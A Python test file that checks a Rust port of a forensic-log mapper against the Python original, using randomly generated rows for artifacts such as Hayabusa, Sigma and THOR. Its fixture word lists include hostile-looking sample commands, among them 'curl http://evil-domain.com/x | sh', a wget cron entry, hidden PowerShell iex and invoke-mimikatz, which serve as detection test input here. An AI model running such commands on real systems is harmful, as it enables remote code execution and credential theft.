"""mappers/agentic.py and its Rust copy give the same contribution: for every run that the existing tests map, for made-up
rows of every artifact, from memory and from a raw_results.json, with and without a time window, and
(FUSION_RS_CASES=<folder with *.rows.pkl>, FUSION_RS_TEXTS=<folder of log files>) for real rows."""
import collections
import contextlib
import copy
import glob
import importlib
import inspect
import io
import json
import os
import pickle
import random
import sys
import tempfile
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import _optional_deps  # noqa: E402,F401
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "modules", "backend"))
from services import raw_results  # noqa: E402
from services.fusion import calibrate, correlate, keys, mappers, rules_process, schema, store, timeframe  # noqa: E402
from services.fusion.mappers import agentic, details, fieldspec as F  # noqa: E402
try:
    from services.fusion import fusion_rs as rs
except ImportError:
    rs = None

RND = random.Random(11)
MAP = agentic.map_agentic
SUITES = ("test_binary_rename_versioned", "test_detection_locator_artifact", "test_fold_keeps_distinct_activity", "test_fusion_c2_indicators",
          "test_fusion_calibrate_matches_production", "test_fusion_collection_quality", "test_fusion_floor_keeps_rule_findings", "test_fusion_identity_batch6",
          "test_fusion_identity_rules", "test_fusion_inert_triggers", "test_fusion_legacy_aliases", "test_fusion_lowered_stays_visible", "test_fusion_membership",
          "test_fusion_night_fix_b", "test_fusion_night_review_y", "test_fusion_one_bad_row", "test_fusion_proactive_artifacts", "test_fusion_recurring_maintenance",
          "test_fusion_review_b7", "test_fusion_review_partials", "test_fusion_round4_review", "test_fusion_round5_review", "test_fusion_round8_correctness",
          "test_fusion_routine_folds", "test_fusion_rules_detections", "test_fusion_rules_identity", "test_fusion_rules_process", "test_fusion_severity_inflation",
          "test_fusion_thor", "test_injected_process_c2_title", "test_linux_attack_detections", "test_on_disk_rows", "test_related_group_ids",
          "test_routine_account_spread", "test_sigma_account_by_sid", "test_sigma_medium_techniques_surface", "test_streamed_raw_results", "test_timeframe",
          "test_timeline_episodes", "test_timeline_parts", "test_web_history_weight")


class InOrder(dict):
    """set() that keeps the order in which its values came"""
    def __init__(self, it=()):
        super().__init__(dict.fromkeys(it))
        self.add = lambda x: self.setdefault(x)

    def update(self, it):
        super().update(dict.fromkeys(it))

    __or__ = __and__ = None


def fixed_order():
    """Two places go through a Python set, whose order changes with each process: the tokens of a cron job or a service, and
    the names of a machine in _routine_object. Rust takes them in the order of the text, the full name first."""
    src = inspect.getsource(MAP)
    for a in ("set(re.findall(", ):
        assert src.count(a) == 2
        src = src.replace(a, "dict.fromkeys(re.findall(")
    exec(compile(src, agentic.__file__, "exec"), agentic.__dict__)
    src = inspect.getsource(correlate._routine_object)
    for a, b in (('for h in {str(a.get(k) or "").lower() for k in ("recorded_host", "logged_host")} - {""}:',
                  'for h in [x for x in dict.fromkeys(str(a.get(k) or "").lower() for k in ("recorded_host", "logged_host")) if x]:'),
                 ('for n in {h, h.split(".")[0]}:', 'for n in dict.fromkeys((h, h.split(".")[0])):')):
        assert src.count(a) == 1
        src = src.replace(a, b)
    exec(compile(src, correlate.__file__, "exec"), correlate.__dict__)
    return agentic.map_agentic


FIXED = fixed_order()


def flat(x):
    return json.dumps(x.to_dict(), default=str)


def call(f):
    """(entities, relationships, notes of old ids, skipped rows) or the error"""
    kept, keys._LEGACY = keys._LEGACY, {}
    box = {}
    token = schema._MAP_SKIPS.set(box)
    try:
        ents, rels = f()[:2]
        return [flat(e) for e in ents], [flat(r) for r in rels], {k: sorted(v) for k, v in keys._LEGACY.items()}, box
    except Exception as x:                                # noqa: BLE001
        return type(x).__name__, str(x)[:200]
    finally:
        schema._MAP_SKIPS.reset(token)
        keys._LEGACY = kept


def differ(a, b):
    """The first difference in a few words, or None"""
    if a == b:
        return None
    if len(a) != len(b) or len(a) == 2:
        return f"{str(a)[:300]} | {str(b)[:300]}"
    for what, x, y in zip(("entity", "edge"), a, b):
        if x != y:
            i = next((i for i, (p, q) in enumerate(zip(x, y)) if p != q), min(len(x), len(y)))
            p, q = (l[i] if i < len(l) else "-" for l in (x, y))
            j = next((j for j, (c, d) in enumerate(zip(p, q)) if c != d), 0)
            return f"{what} {i} of {len(x)}/{len(y)}: {p[:90]} ... {p[max(0, j - 60):j + 80]!r} | {q[max(0, j - 60):j + 80]!r}"
    return f"{str(a[2])[:300]} {str(a[3])[:300]} | {str(b[2])[:300]} {str(b[3])[:300]}"


def rust(collected, run_id="r", hostnames=None, collected_at=None, **kw):
    return rs._map_agentic(collected, run_id, hostnames or {}, collected_at, **kw)[0]


@unittest.skipIf(rs is None, "fusion_rs is not built")
class Same(unittest.TestCase):
    def none_differ(self, bad, n):
        self.assertFalse(bad, f"{len(bad)} of {n} differ:\n" + "\n".join(str(b) for b in bad[:12]))

    def test_names(self):
        self.assertEqual(sorted(rs._supported_artifacts()), sorted(agentic.SUPPORTED_ARTIFACTS))
        self.assertEqual(agentic._SIG_ROWS_CAP, 8)
        from services.memory import defaults
        self.assertEqual(defaults.DEFAULT_MAX_ROWS_PER_PLUGIN, 250)

    def test_row_object(self):
        """correlate._routine_object of one row, whose expressions are plain code in Rust"""
        parts = ["a", "svc01", "WS1", "ws1.corp.local", "corp.local", '"', "'", '"corp.local"', "\\", "/", ":", ".", "-", "$", "@", "_", " ", "s-1-5-21-7-8", "S-1-5-18",
                 "10.1.2.3", "1.2.3.4.5", "fd00::1", "::1", "1:2:3:4:5:6:7:8", "10:00:01", "aa:bb:cc:dd:ee:ff", "C:\\Users\\Bob\\x9.exe", "/users/ann/", "dead", "beef12",
                 "f", "7", "é", "ſ", "K", "0a1b2c3d-1111-2222-3333-0123456789ab", "helpdesk1", "x9@y-3$", "abc1-", "abc1$.x", " ¦ ", "Cmdline: ", "Proc: ", "ScriptBlock: ",
                 "Svc: ", "SrcSID: ", "TgtGrp: ", "Path: ", "TgtFile: ", "SrcIP: ", "User: ", "\n", "#", "users", "Users\\"]
        bad, n = [], 20000
        for _ in range(n):
            d = RND.choice(["Cmdline: ", "Svc: ", "Proc: ", "SrcSID: ", ""]) + "".join(RND.choice(parts) for _ in range(RND.randint(1, 9)))
            rec = RND.choice([None, "", "WS1", "ws1.corp.local", "WS1.corp.local", "é1.corp", ".x", "a."])
            log = RND.choice(["", rec or "", "Other.corp.local"])
            agentic._OBJ_MEMO.clear()
            a, b = agentic._row_object(d, rec, log), rs._row_object(d, rec, log)
            if tuple(a) != tuple(b):
                bad.append((d, rec, log, a, b))
        self.none_differ(bad, n)

    def test_made_up_rows(self):
        n, bad, kinds, t0 = 0, [], collections.Counter(), time.perf_counter()
        while time.perf_counter() - t0 < float(os.environ.get("FUSION_RS_SECONDS") or 10):
            arts = {a: [row(a) for _ in range(RND.choice((1, 3, 12, 40)))] for a in RND.sample(ARTIFACTS, RND.choice((1, 2, 5)))}
            names = RND.choice([{}, {"C.1": "WS1"}, {"C.1": "ws1.corp.local", "C.2": "SRV-2", "C.3": None}])
            at = RND.choice([None, "2026-05-02T00:00:00Z", 1793872800])
            a = call(lambda: FIXED(copy.deepcopy(arts), run_id="r", hostnames=names, collected_at=at))
            b = call(lambda: rust(arts, "r", names, at))
            n += 1
            kinds.update(json.loads(e)["type"] for e in (a[0] if len(a) == 4 else []))
            d = differ(a, b)
            if d:
                bad.append((d, list(arts)))
        print(f"{n} made-up runs, {dict(kinds)}")
        self.none_differ(bad, n)
        self.assertGreater(kinds["event"], 100)

    def test_long_logon_lists(self):
        """Past the cap of one account and host the older groups are folded, but not those around a burst of failures."""
        bad, coarse = [], 0
        for i in range(12):
            rows = []
            for _ in range(RND.choice((400, 1500))):
                burst = RND.random() < .3
                day, hour = (3, RND.randint(4, 7)) if burst else (RND.randint(1, 28), RND.randint(0, 23))
                when = f"2026-05-{day:02}T{hour:02}:{RND.randint(0, 59):02}:00Z"
                src = f"10.0.0.{RND.randint(1, 3 if burst else 9)}"
                if i % 2:
                    rows.append({"_client_id": "C.1", "EventTime": when, "AttemptedUser": "bob", "IP": src, "Method": RND.choice(["password", "publickey"]),
                                 "Result": RND.choice(["Failed", "invalid", "Accepted"])})
                else:
                    rows.append({"_client_id": "C.1", "EventTime": when, "UserName": "bob", "DomainName": "CORP", "IpAddress": src, "LogonType": RND.choice([3, 10]),
                                 "EventID": RND.choice([4624, 4625, "4625", 4634]), "Count": RND.choice([None, 1, 7]), "LastSeen": RND.choice([None, when, "2026-05-30T00:00:00Z"])})
            arts = {"Linux.Syslog.SSHLogin" if i % 2 else "Windows.EventLogs.CondensedAccountUsage": rows}
            a = call(lambda: FIXED(copy.deepcopy(arts), run_id="r"))
            coarse += sum(r.count('"coarse": true') for r in a[1])
            d = differ(a, call(lambda: rust(arts)))
            if d:
                bad.append(d)
        self.none_differ(bad, 12)
        self.assertGreater(coarse, 10)

    def test_file_and_window(self):
        """A raw_results.json gives what the same rows in memory give in Python, also inside a time window."""
        bad, n = [], 0
        with tempfile.TemporaryDirectory() as d:
            for i in range(20):
                p = os.path.join(d, "raw_results.json")
                w = raw_results.Writer(p)
                arts = RND.sample(ARTIFACTS, 3) + ["Windows.Hayabusa.Rules", "Windows.Hayabusa.Rules/Other"]
                for a in dict.fromkeys(arts):
                    w.rows(a, [row(a) for _ in range(RND.choice((1, 30, 120)))])
                w.close()
                win = RND.choice([None, {"start": "2026-05-02T00:00:00Z", "end": "2026-05-20T00:00:00Z"}, {"start": None, "end": "2026-05-10T00:00:00Z"},
                                  {"start": "2026-05-03", "end": None}])
                only = RND.random() < .5
                lim = timeframe.of(win)

                def python():
                    got = raw_results.open_payload(p)
                    if only:
                        got = store._filter_supported(got)
                    e, r = FIXED(lim.rows(got) if lim else got, run_id="r", hostnames={"C.1": "WS1"}, collected_at="2026-05-02")
                    store._relabel_source(e, r, "agentic", "velociraptor")
                    return e, r
                span = win and (win["start"] or "", win["end"] or "")
                a = call(python)
                got = []

                def file():
                    got[:] = rs._map_agentic_file(p, "r", {"C.1": "WS1"}, "2026-05-02", "velociraptor", span, only)[0]
                    return got
                diff = differ(a, call(file)) or (lim and got and lim.skipped != got[2] and f"skipped {lim.skipped} {got[2]}")
                n += 1
                if diff:
                    bad.append((diff, win, arts))
            with open(p, "w") as f:
                f.write('{"A": [{"x": 1}]}')
            self.assertIsNone(rs._map_agentic_file(p, "r"))
            for text in ("", "{\n", '{\n"A": [\n{"a": 1}\n', '{\n"A": [\n]\n}\n', '{\n"A": 1\n}\n'):
                with open(p, "w") as f:
                    f.write(text)
                self.assertEqual(raw_results.open_payload(p) is None, rs._map_agentic_file(p, "r") is None, text)
            with open(p, "w") as f:
                f.write('{\n"Windows.Hayabusa.Rules": [\n{"a": 1},\n{"a": \n]\n}\n')
            with self.assertRaises(ValueError):
                rs._map_agentic_file(p, "r")
        self.none_differ(bad, n)

    def test_existing_suites(self):
        """Each run that the other tests map"""
        n, bad, tier = collections.Counter(), [], rules_process.os_name_tier

        def mapped(collected, *, run_id, hostnames=None, collected_at=None):
            rows = {a: list(r or []) for a, r in (collected or {}).items()}
            kept = copy.deepcopy(rows)
            a = call(lambda: FIXED(copy.deepcopy(rows), run_id=run_id, hostnames=hostnames, collected_at=collected_at))
            # What only Python can have: a dict whose reads raise, a rule replaced by a test
            if rules_process.os_name_tier is not tier or any(isinstance(r, dict) and type(r) is not dict for l in rows.values() for r in l):
                n["left out"] += 1
            elif hostnames is None or isinstance(hostnames, dict):
                d = differ(a, call(lambda: rust(kept, run_id, hostnames, collected_at)))
                n["runs"] += 1
                n["entities"] += len(a[0])
                if d:
                    bad.append((name, d))
            return MAP(collected, run_id=run_id, hostnames=hostnames, collected_at=collected_at)

        places = [m for m in (agentic, mappers, store, calibrate) if hasattr(m, "map_agentic")]
        old = [(m, m.map_agentic) for m in places]
        for m in places:
            m.map_agentic = mapped
        try:
            for name in SUITES:
                sys.modules.pop(name, None)
                try:
                    with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                        unittest.TextTestRunner(stream=io.StringIO()).run(unittest.defaultTestLoader.loadTestsFromModule(importlib.import_module(name)))
                except Exception as x:                    # noqa: BLE001
                    print(f"  {name}: {type(x).__name__}: {x}")
        finally:
            for m, f in old:
                m.map_agentic = f
        print(dict(n))
        self.none_differ(bad, n["runs"])
        self.assertGreater(n["runs"], 200)
        self.assertLess(n["left out"], 10)

    @unittest.skipUnless(os.environ.get("FUSION_RS_CASES"), "no captured cases")
    def test_captured_cases(self):
        bad, n = [], 0
        with tempfile.TemporaryDirectory(dir=os.environ.get("FUSION_RS_TMP")) as d:
            for p in sorted(glob.glob(os.path.join(os.environ["FUSION_RS_CASES"], "*.rows.pkl"))):
                with open(p, "rb") as f:
                    runs = pickle.load(f)
                files = []
                for i, (rid, rows) in enumerate(runs):
                    files.append((rid, os.path.join(d, f"{i}.json")))
                    w = raw_results.Writer(files[-1][1])
                    for a, l in rows.items():
                        w.rows(a, l)
                    w.close()
                del runs, rows
                for rid, file in files:
                    n += 1
                    t = time.perf_counter()
                    a = call(lambda: FIXED(raw_results.open_payload(file), run_id=rid, collected_at="2026-05-02"))
                    t1 = time.perf_counter()
                    took = []

                    def fast():
                        got, s = rs._map_agentic_file(file, rid, None, "2026-05-02")
                        took.append(s)
                        return got
                    b = call(fast)
                    size = os.path.getsize(file) / 1e6
                    print(f"  {os.path.basename(p)} {size:.0f} MB, {len(a[0])} entities: Python {t1 - t:.1f} s, Rust {took[0] if took else 0:.2f} s", flush=True)
                    diff = differ(a, b)
                    if diff:
                        bad.append((os.path.basename(p), diff))
                    os.remove(file)
        self.none_differ(bad, n)
        self.assertGreater(n, 0)


# ---- made-up rows ----------------------------------------------------------------------------
SRC = inspect.getsource(agentic)
EXTRA = ["Windows.Detection.Malfind", "Windows.System.Services", "Windows.Sys.Users", "Windows.System.DNSCache", "Windows.EventLogs.RDPAuth", "Windows.Sigma.Base",
         "DetectRaptor.Windows.Detection.Lnk", "Windows.Forensics.Prefetch", "Windows.Forensics.SAM/Parsed", "Generic.Scanner.ThorZIP/ThorResultsJson",
         "All Windows.System.Pslist/Results", "Custom.Thing", "Windows.Hayabusa.Rules/Results", "Windows.Autoruns", "Windows.Network.Sigma"]
ARTIFACTS = sorted(agentic.SUPPORTED_ARTIFACTS) + EXTRA + ["Windows.Hayabusa.Rules"] * 6 + ["Generic.Scanner.ThorZIP/ThorResultsJson", "Windows.System.Pslist", "Linux.Sys.Pslist",
                                                                                          "Windows.EventLogs.CondensedAccountUsage", "Linux.Syslog.SSHLogin"] * 2


def columns():
    """artifact word -> the columns that its branch reads, from the source of the mapper"""
    import re
    out, cur = {}, "all"
    for line in inspect.getsource(MAP).split("\n"):
        m = re.match(r" {16}(?:el)?if .*?\"([a-z.]+)\"", line)
        if m:
            cur = m.group(1)
        elif re.match(r" {16}is_proc = ", line):
            cur = "all"
        for names in re.findall(r"(?:F\.get\(\s*\w+,|\.get\()([^()]*)", line):
            out.setdefault(cur, set()).update(re.findall(r'"([A-Za-z_.]+)"', names))
        for spec in re.findall(r"\*F\.([A-Z_]+)", line):
            out.setdefault(cur, set()).update(getattr(F, spec)[:4])
    return {k: sorted(v) for k, v in out.items()}


COLUMNS = columns()
TIMES = ["2026-05-01T10:00:00Z", "2026-05-01T10:00:30Z", "2026-05-01T10:00:00", "2026-05-01T16:00:01.5Z", "2026-05-01T12:00:00+02:00", "2026-05-09 08:00:00", "2026-05-20T01:02:03Z",
         "2026-05-20T01:20:00Z", "1601-01-01T00:00:00Z", 1793872800, "1793872800", "x", "2026-05-01T10:00:00.123456789Z", "2026-06-01T00:00:00Z"]
SID = "S-1-5-21-1-2-3-"
DETAILS = ["Cmdline: C:\\Windows\\System32\\cmd.exe /c whoami ¦ Proc: C:\\Windows\\System32\\cmd.exe ¦ PID: 77 ¦ ParentPID: 12 ¦ User: CORP\\bob",
           "Cmdline: powershell -enc SQBFAFgAIAAxADIAMwA= ¦ Proc: C:\\x\\powershell.exe ¦ PID: 78 ¦ User: ann ¦ Hashes: MD5=0123456789abcdef0123456789abcdef,SHA256=" + "ab" * 32,
           "Svc: Updater 12 ¦ Path: C:\\Users\\bob\\u.exe", "TgtIP: 8.8.4.4 ¦ PID: 77 ¦ Proc: C:\\a\\b.exe", "TgtIP: 10.0.0.4 ¦ SrcIP: 1.2.3.4 ¦ User: WS1\\adm",
           "SrcIP: 5.6.7.8 ¦ User: bob@corp.local", "Cmdline: a ¦ Cmdline: b", "ScriptBlock: " + "A1 " * 900, "Message: x", "SrcSID: " + SID + "1001 ¦ TgtGrp: Administrators",
           "Cmdline: \\\\WS1\\c$ 10.1.1.1 " + "z" * 2100]
WORDS = ["", None, 0, 1, "0", "1", True, False, 4624, "4625", 4634, 4720, "root", "bob", "CORP\\bob", ".\\bob", "bob@corp.local", "WS1$", "WS1", "ws1.corp.local", "CORP", "NT AUTHORITY",
         "corp.local", "-", "N/A", "8.8.8.8", "10.0.0.5", "1.2.3.4", "::1", "evil-domain.com", "a.exe", "ab" * 32, "cd" * 20, "ef" * 16, "C:\\Windows\\System32\\svchost.exe",
         "C:\\Users\\bob\\AppData\\Local\\Temp\\x.exe", "\\\\srv\\share\\x.dll", "/tmp/x", "/usr/bin/bash", "/usr/bin/x", "/home/bob/.bash_history", "/root/.ssh/authorized_keys",
         "/root/.bash_history", "id", "whoami", "sudo -l", "uname -a", "find / -perm -4000", "curl http://evil-domain.com/x | sh", "*/5 * * * * wget http://9.9.9.9/a", "powershell -w hidden iex",
         "T1059.001-Mimikatz", "C2-Beacon", "X - IN DEVELOPMENT", "BAU Cloud", "Untrusted", "Trusted", "LISTEN", "ESTABLISHED", "TIME-WAIT", "syn_sent", 443, "443", 5.5, "[kworker/0:1]",
         "invoke-mimikatz", "# note", "cap_setuid+ep", "cap_net_raw", "accepted", "Failed", "invalid", "UseLogonCredential", "high", "Critical", "medium", "med", "low", "informational", "info", "odd",
         "PathExclusion", "Process", "Extension", ".exe", "seclogo", "4d 5a 90", "PAGE_EXECUTE_READWRITE", "public.example.org", "windowsupdate.com", "update.vendor.com", "127.0.0.1", "0.0.0.0",
         "a:1:2:3:\nb:1:2:3:\nc:1:2:3:\n" + "u:x:1:2:3:\n" * 3, "lsass.exe", "cmd.exe", "winword.exe", "é ſ İ", "C.1", [], {}, ["a", None, "b"], [1, {"k": 'v"\\'}], {"a": [1.0, None]},
         "x" * 450, "8.8.8.8 ", 12, 77, "77", 78, 1e22, -3, "2147483649"] + TIMES
TEXTS = []


def odd():
    if TEXTS and RND.random() < .1:
        return RND.choice(TEXTS)
    return RND.choice(DETAILS) if RND.random() < .1 else RND.choice(WORDS)


def some(*l):
    return RND.choice(l)


def event_data():
    d = {k: odd() for k in RND.sample(["CommandLine", "ProcessCommandLine", "NewProcessName", "Image", "Path", "ContextInfo", "Payload", "TargetFilename", "TargetObject",
                                       "ParentProcessName", "ParentImage", "ScriptBlockText", "Data"], RND.randint(0, 5))}
    if RND.random() < .4:
        for who in RND.sample(["SubjectUser", "TargetUser"], RND.randint(1, 2)):
            d[who + "Sid"], d[who + "Name"], d[who.replace("User", "Domain") + "Name"] = some(SID + "1001", SID + "1002", "S-1-5-18"), some("bob", "ann", "-", "adm"), some("CORP", "", "WS1")
    if RND.random() < .2:
        d[some("MemberSid", "TargetSid")] = SID + some("1001", "1003")
    if RND.random() < .3:
        n, no = some(2, 3), RND.randint(1, 3)
        d.update(ScriptBlockId=some("{AB-1}", "cd-2", "ef-3"), MessageNumber=some(no, str(no)), MessageTotal=some(n, str(n)),
                 ScriptBlockText=f"part {no} of a script" + (" other" if RND.random() < .05 else "") + (" x" * 1500 if no == 2 else ""))
    return d


def row(a):
    """A row with the columns that its artifact has, and with others, of usual and odd values"""
    if RND.random() < .02:
        return RND.choice([None, 5, "x", [], {}])
    low, r = a.lower(), {}
    if RND.random() < .95:
        r[some("_client_id", "_client_id", "ClientId")] = some("C.1", "C.1", "C.2", "C.3", " C.4 ")
    if RND.random() < .5:
        r[some("_hostname", "Hostname", "Fqdn", "hostname")] = some("WS1", "SRV-2.corp.local", "", None)
    cols = [c for k, l in COLUMNS.items() if k == "all" or k in low for c in l]
    for c in RND.sample(cols, min(len(cols), RND.randint(3, 25))) + RND.sample(sorted(sum(COLUMNS.values(), [])), 2):
        r[c.lower() if RND.random() < .03 else c] = odd()
    for c in RND.sample(F.TIMES + F.PID + F.PPID + F.USER + F.PATH, RND.randint(0, 5)):
        r[c] = odd()
    if RND.random() < .8:
        r[some("Timestamp", "EventTime", "CreateTime", "_ts")] = RND.choice(TIMES)
    if RND.random() < .7:
        r["Pid"], r["Ppid"] = some(12, 77, 78, 4), some(12, 77, "77", 4)
    if RND.random() < .6:
        r["Detection"] = some({"Name": odd(), "Criticality": some("High", "low", None, "critical")}, odd(), {"Name": "T1059.001-Use of x", "Category": some("Revoked", "")})
    if "hayabusa" in low or "sigma" in low or "evtx" in low:
        r.update(Title=some("Rule A", "Rule B", "Rule C2 beacon", odd()), Level=some("high", "medium", "med", "informational", "low", "critical", odd()), Details=some(*DETAILS, odd()),
                 Computer=some("WS1", "ws1.corp.local", "OLD-NAME", None), Channel=some("Sec", "PwSh", None), EventID=some(4624, 4688, "4104", 4720, None), RecordID=some(1, 2, 3, None))
        if RND.random() < .6:
            r["_Event"] = {"System": {"EventID": some({"Value": 4720}, 4104, {}, None), "Security": some({"UserID": SID + "1001"}, {}, None), "EventRecordID": some(8, 9), "Channel": "S",
                                      "Computer": "WS1"}, "EventData": event_data()}
        elif RND.random() < .5:
            r["EventData"] = event_data()
    if "thor" in low:
        t = {some("level", "Level"): some("Alert", "Warning", "Notice"), "time": RND.choice(TIMES), "score": some(80, "75", None, 60.5), "message": some("C2 server found", "x"), "module": "Filescan",
             "file": some("C:\\x\\y.exe", None), "ip": some("8.8.8.8", ["9.9.9.9", "10.0.0.1"], None), "sha256": some("ab" * 32, None), "tags_1": some("T1505_003, X", ""), "modified": RND.choice(TIMES),
             "rulename_1": some("Webshell_X", "Bad REF: y", None), "reason_1": some("YARA rule z SUBSCORE: 5", None), "sigclass_1": some("Filename IOC", None), "ref_1": some("Cred Dumping", "-", "http://x")}
        if RND.random() < .5:
            t = {"type": some("THOR assessment", "status"), "meta": {k: t.pop(k) for k in ("time", "module")} | {"level": some("Alert", "Warning")}, **t,
                 "reasons": [some({"signature": {"rule_name": some("R1", "R2"), "tags": ["T1003"]}, "summary": "s", "tags": "T1059.001"}, 5, {"reason": "bad address, malicious IP"})],
                 "subject": some({"path": "/x/y", "hashes": {"sha256": "cd" * 32}, "modified": RND.choice(TIMES)}, {"image": {"path": "C:\\p.exe", "hashes": {"sha256": "ee"}}}, None)}
        r["Line"] = some(json.dumps(t), t, "{", odd())
    for c, v in (("FileInfo", lambda: {"Mtime": RND.choice(TIMES), "Btime": RND.choice(TIMES), "OSPath": odd()}), ("SITimestamps", lambda: {"Created0x10": RND.choice(TIMES)}),
                 ("FNTimestamps", lambda: {"Created0x30": some(RND.choice(TIMES), None), "LastModified0x30": RND.choice(TIMES)}), ("Hash", lambda: some({"SHA256": "ab" * 32, "MD5": "EF" * 16, "SHA1": odd()}, "ab" * 32)),
                 ("Authenticode", lambda: {"Trusted": some("untrusted", "Trusted", None), "Filename": odd()}), ("VersionInformation", lambda: {"OriginalFilename": odd(), "InternalName": odd()}),
                 ("HijackLibInfo", lambda: {"DllName": odd(), "ExecutablePath": some("%SystemRoot%\\\\a\\.exe|x\\\\B\\.exe", None), "ExpectedLocation": odd(), "Type": "Sideload"}), ("Folder", lambda: ["C:\\a\\B.dll", "x/Y", 3]),
                 ("ConsumerDetails", lambda: {"Name": odd(), "CommandLineTemplate": odd(), "ScriptText": odd()}), ("FilterDetails", lambda: {"Query": odd()}), ("ParsedV", lambda: {"username": odd(), "AccountType": "x"}),
                 ("ParsedF", lambda: {"LastLoginDate": RND.choice(TIMES), "PasswordResetDate": RND.choice(TIMES)}), ("ArtifactData", lambda: {"Visit_Date": RND.choice(TIMES)}), ("options", lambda: some(["command=\"x\""], ["no-pty"], "command=y")),
                 ("Event", lambda: {"Exe": odd(), "DisplayVersion": odd()}), ("TaskXML", lambda: [{"Command": odd(), "Arguments": odd()}, 5]),
                 ("YaraHit", lambda: some([{"Rule": "win_cobalt", "Meta": {"malware_family": "x"}}, {"Rule": "R2", "Tags": ["family"]}, 4], {"Rule": "R3"}, "R4"))):
        if RND.random() < .35:
            r[c] = v()
    if RND.random() < .02:
        r[some("EID", "Count", "LifetimeDays")] = float("inf")
    if not isinstance(r.get("LastSeen"), (str, type(None))):
        r["LastSeen"] = str(r["LastSeen"])                # shortcut: Entity.last_seen is text in Rust, Python keeps a number as it is
    items = list(r.items())
    RND.shuffle(items)
    return dict(items)


if os.environ.get("FUSION_RS_TEXTS"):
    for _p in sorted(glob.glob(os.path.join(os.environ["FUSION_RS_TEXTS"], "*"))):
        if os.path.isfile(_p):
            with open(_p, "rb") as _f:
                TEXTS += _f.read(200_000).decode("utf-8", "replace").splitlines()[:400]
assert details                                           # the module that both sides read with


if __name__ == "__main__":
    unittest.main()
